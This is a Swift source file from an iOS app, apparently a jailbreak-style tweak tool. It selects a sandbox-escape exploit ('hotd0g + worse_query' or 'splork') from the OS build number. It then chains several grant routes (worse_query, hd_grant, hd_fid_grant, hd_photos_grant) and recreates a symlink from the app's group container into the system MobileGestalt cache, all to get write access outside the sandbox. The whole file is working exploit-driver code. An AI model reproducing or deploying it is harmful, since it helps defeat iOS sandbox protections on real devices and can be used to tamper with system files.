import Foundation
import Darwin

enum ExploitKind: String {
    case hotd0gWorse = "hotd0g + worse_query"
    case splork      = "splork (not linked)"
    case unknown     = "unknown"
}

enum SandboxError: Error, LocalizedError {
    case splorkNotLinked
    case grantFailed(String)

    var errorDescription: String? {
        switch self {
        case .splorkNotLinked:    return "splork exploit not linked in this build"
        case .grantFailed(let p): return "cannot grant sandbox access for \(p)"
        }
    }
}

struct SandboxManager {
    static let appGroup = "group.cc.forcequit.splork"

    private static var mgGranted = false
    private static let mgLock = NSLock()

    private static let mgCachesDir =
        "/private/var/containers/Shared/SystemGroup/"
        + "systemgroup.com.apple.mobilegestaltcache/Library/Caches"
    private static let mgPlistPath = mgCachesDir + "/com.apple.MobileGestalt.plist"

    static func currentBuild() -> String {
        var size = 0
        sysctlbyname("kern.osversion", nil, &size, nil, 0)
        guard size > 0 else { return "" }
        var buf = [CChar](repeating: 0, count: size)
        if sysctlbyname("kern.osversion", &buf, &size, nil, 0) == 0 {
            return String(cString: buf)
        }
        return ""
    }

    static func currentExploit() -> ExploitKind {
        let b = currentBuild()
        guard !b.isEmpty else { return .unknown }
        return b <= "24C5037i" ? .hotd0gWorse : .splork
    }

    // MARK: - paths

    /// Path in the app's own App Group container. When the symlink is in place,
    /// this points to the real MobileGestalt plist and the extension covers it
    /// through the symlink path.
    static func groupCachesPlistPath() -> String? {
        guard let groupRoot = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: appGroup) else { return nil }
        return groupRoot.appendingPathComponent("Library/Caches/com.apple.MobileGestalt.plist").path
    }

    static func groupCachesDir() -> String? {
        guard let groupRoot = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: appGroup) else { return nil }
        return groupRoot.appendingPathComponent("Library/Caches").path
    }

    // MARK: - helpers

    private static func ensureGroupLibrary() {
        guard let groupRoot = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: appGroup) else { return }
        let library = groupRoot.appendingPathComponent("Library").path
        try? FileManager.default.createDirectory(
            atPath: library, withIntermediateDirectories: true, attributes: nil)
    }

    /// worse_query's own clean_symlink() deletes the symlink at the end so the
    /// path-based extension is orphaned. Recreate it manually.
    private static func recreateSymlink() {
        guard let groupRoot = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: appGroup) else { return }
        let library = groupRoot.appendingPathComponent("Library").path
        let cachesDir = groupRoot.appendingPathComponent("Library/Caches").path
        let fm = FileManager.default
        try? fm.createDirectory(atPath: library, withIntermediateDirectories: true, attributes: nil)
        try? fm.removeItem(atPath: cachesDir)
        try? fm.createSymbolicLink(atPath: cachesDir, withDestinationPath: mgCachesDir)
    }

    private static func canWrite(dir: String) -> Bool {
        let probe = dir + "/.splork_probe_\(UUID().uuidString)"
        let ok = FileManager.default.createFile(atPath: probe, contents: Data())
        if ok {
            try? FileManager.default.removeItem(atPath: probe)
        }
        return ok
    }

    private static func canWriteViaSymlink() -> Bool {
        guard let symDir = groupCachesDir() else { return false }
        return canWrite(dir: symDir)
    }

    // MARK: - MobileGestalt grant

    static func grantMobileGestalt() -> Bool {
        guard currentExploit() != .splork else {
            print("[grant] MobileGestalt: splork not linked")
            return false
        }

        mgLock.lock()
        defer { mgLock.unlock() }

        if mgGranted { return true }

        ensureGroupLibrary()

        let altFlags = ProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 26

        // Route 1: worse_query with create_dir=true skips the lstat pre-check
        // (the target isn't stat-able before a grant, so lstat=false always
        // bounced with -255). Daemon resolves the symlink itself.
        let h = worse_query(mgCachesDir, appGroup, altFlags, true)
        if h > 0 {
            // worse_query cleaned our symlink at the end — put it back so the
            // extension (whichever path it scoped to) stays connected.
            recreateSymlink()

            let wDirect  = canWrite(dir: mgCachesDir)
            let wSymlink = canWriteViaSymlink()
            print("[grant] worse_query → handle \(h), writable direct=\(wDirect) symlink=\(wSymlink)")
            if wDirect || wSymlink {
                mgGranted = true
                return true
            }
            print("[grant] worse_query gave handle but write refused — extension is read-only")
        } else {
            print("[grant] worse_query returned \(h) (-1 ag, -2 dlsym, -3 query, -4 symlink, -5 daemon reject, -6 no token)")
        }

        // Route 2: VoiceShortcuts bookmark (read-only on this path, but still
        // useful — backup works through it).
        if let r = hd_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            let wDirect  = canWrite(dir: mgCachesDir)
            let wSymlink = canWriteViaSymlink()
            print("[grant] hd_grant → writable direct=\(wDirect) symlink=\(wSymlink)")
            if wDirect || wSymlink {
                mgGranted = true
                return true
            }
        } else {
            print("[grant] hd_grant failed")
        }

        // Route 3: fid
        if let r = hd_fid_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            let w = canWrite(dir: mgCachesDir)
            print("[grant] hd_fid_grant → writable=\(w)")
            if w { mgGranted = true; return true }
        } else {
            print("[grant] hd_fid_grant failed")
        }

        // Route 4: verify any read access
        if access(mgCachesDir, R_OK) == 0 || access(mgPlistPath, R_OK) == 0 {
            print("[grant] MobileGestalt readable only — no write route succeeded")
            mgGranted = true
            return true
        }

        print("[grant] MobileGestalt: all routes failed")
        return false
    }

    static func mobileGestaltWritable() -> Bool {
        return canWrite(dir: mgCachesDir) || canWriteViaSymlink()
    }

    // MARK: - generic grant

    private static func tryExact(_ path: String) -> Bool {
        if path.contains("systemgroup.com.apple.mobilegestaltcache") {
            return grantMobileGestalt()
        }

        let alt = ProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 26

        if worse_query(path, appGroup, alt, false) > 0 {
            print("[grant] \(path) → worse_query ok")
            return true
        }
        if let r = hd_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_grant bookmark ok")
            return true
        }
        if let r = hd_fid_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_fid_grant ok")
            return true
        }
        if path.hasPrefix("/private/var/mobile/Media") {
            if let r = hd_photos_grant(path), (r["ok"] as? Bool) == true {
                print("[grant] \(path) → hd_photos_grant ok")
                return true
            }
        }
        return false
    }

    static func grant(_ path: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(path) { return }
        let parent = (path as NSString).deletingLastPathComponent
        if !parent.isEmpty && parent != path, tryExact(parent) { return }
        throw SandboxError.grantFailed(path)
    }

    static func grantDirectory(_ dir: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(dir) { return }
        throw SandboxError.grantFailed(dir)
    }
}